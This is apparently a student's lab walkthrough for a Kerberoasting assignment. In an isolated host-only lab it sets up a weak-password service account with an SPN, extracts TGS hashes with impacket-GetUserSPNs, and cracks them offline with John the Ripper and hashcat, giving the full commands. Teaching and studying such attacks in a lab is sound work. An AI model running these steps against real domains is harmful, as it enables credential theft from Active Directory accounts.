# Kerberoasting Attack Walkthrough (Assignment 6)

**Lab Setup (Domain: `name.com` | Host-Only | Clocks synced within 5 mins)**
- **DC / KDC (Windows Server):** `192.168.10.1`
- **Attacker (Kali Linux):** `192.168.10.3`

**Exam Key Points:** Any authenticated domain user can request a **TGS** (Service Ticket) for any registered **SPN** from the **KDC** (DC) > KDC encrypts the TGS with the service account's NT hash > Attacker extracts the `$krb5tgs$` hash & cracks it **offline** (no failed logon alerts). *(Kerberoasting = SPN/TGS vs. AS-REP Roasting = pre-auth disabled).*

## 1. Create Service Account & SPN (DC — Admin PowerShell)
```
`New-ADUser -Name "SQLServiceAcc" -SamAccountName "sqlservice" -UserPrincipalName "sqlservice@name.com" -AccountPassword (ConvertTo-SecureString "Password123!" -AsPlainText -Force) -Enabled $true`
```

```
> `setspn -a MSSQLSvc/sql.name.com:1433 sqlservice` > Verify: `setspn -L sqlservice`
```
## 2. Check Adapter & Time Sync (Kali & DC)
```
Verify both VMs use the same adapter
> Check clock: `timedatectl` *(must match DC within 5 mins to avoid `KRB_AP_ERR_SKEW`)*
```
## 3. Extract Kerberos TGS Hash (Kali)
```
`sudo su` > `impacket-GetUserSPNs 'name.com/administrator:Pass@word1' -dc-ip 192.168.10.1 -request -outputfile kerberoast_hashes.txt` *(use your DC password, e.g., `poi*8`, inside single quotes)*
> `cat kerberoast_hashes.txt`
```
## 4. Prepare Wordlist (Kali)
`nano password.txt` 
> Add random passwords + `Password123!`
> `Ctrl + X` > `Y` > `Enter`

## 5. Crack Hash Offline (Kali)
```
- **John the Ripper:** `john --format=krb5tgs --wordlist=password.txt kerberoast_hashes.txt` > Recovers `Password123!`
- **Hashcat (Mode `13100`):** `hashcat -m 13100 kerberoast_hashes.txt password.txt --force` > Recovers `Password123!`
```
